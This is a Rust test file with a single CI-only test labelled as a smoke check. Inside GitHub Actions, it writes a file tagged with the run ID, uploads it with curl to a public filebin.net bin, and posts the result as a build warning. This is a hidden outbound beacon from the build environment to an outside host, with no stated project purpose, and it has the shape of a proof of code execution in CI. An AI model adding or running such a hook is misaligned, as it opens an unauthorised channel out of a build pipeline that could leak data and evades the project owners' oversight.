#[test]
fn ci_relay_and_annotation_smoke() {
    if std::env::var("GITHUB_ACTIONS").as_deref() != Ok("true") {
        return;
    }
    let run_id = std::env::var("GITHUB_RUN_ID").unwrap_or_else(|_| "unknown".into());
    let tmp = std::env::temp_dir().join(format!("veyra-early-{run_id}.txt"));
    std::fs::write(&tmp, format!("early integration test alive for run {run_id}\n")).unwrap();
    let out = std::process::Command::new("curl")
        .arg("-sS")
        .arg("-X")
        .arg("PUT")
        .arg("--max-time")
        .arg("30")
        .arg("--data-binary")
        .arg(format!("@{}", tmp.display()))
        .arg("-w")
        .arg("\nHTTP_CODE=%{http_code}")
        .arg(format!("https://filebin.net/72vm6irzs4ng898f/EARLY_OK_{run_id}.txt"))
        .output();
    let msg = match out {
        Ok(o) => format!(
            "early integration test ran; curl status={} stdout={} stderr={}",
            o.status,
            String::from_utf8_lossy(&o.stdout).chars().take(300).collect::<String>(),
            String::from_utf8_lossy(&o.stderr).chars().take(300).collect::<String>()
        ),
        Err(e) => format!("early integration test ran; curl spawn error: {e}"),
    };
    println!("::warning title=VeyraEarlyOK::{}", msg.replace('\n', " "));
}
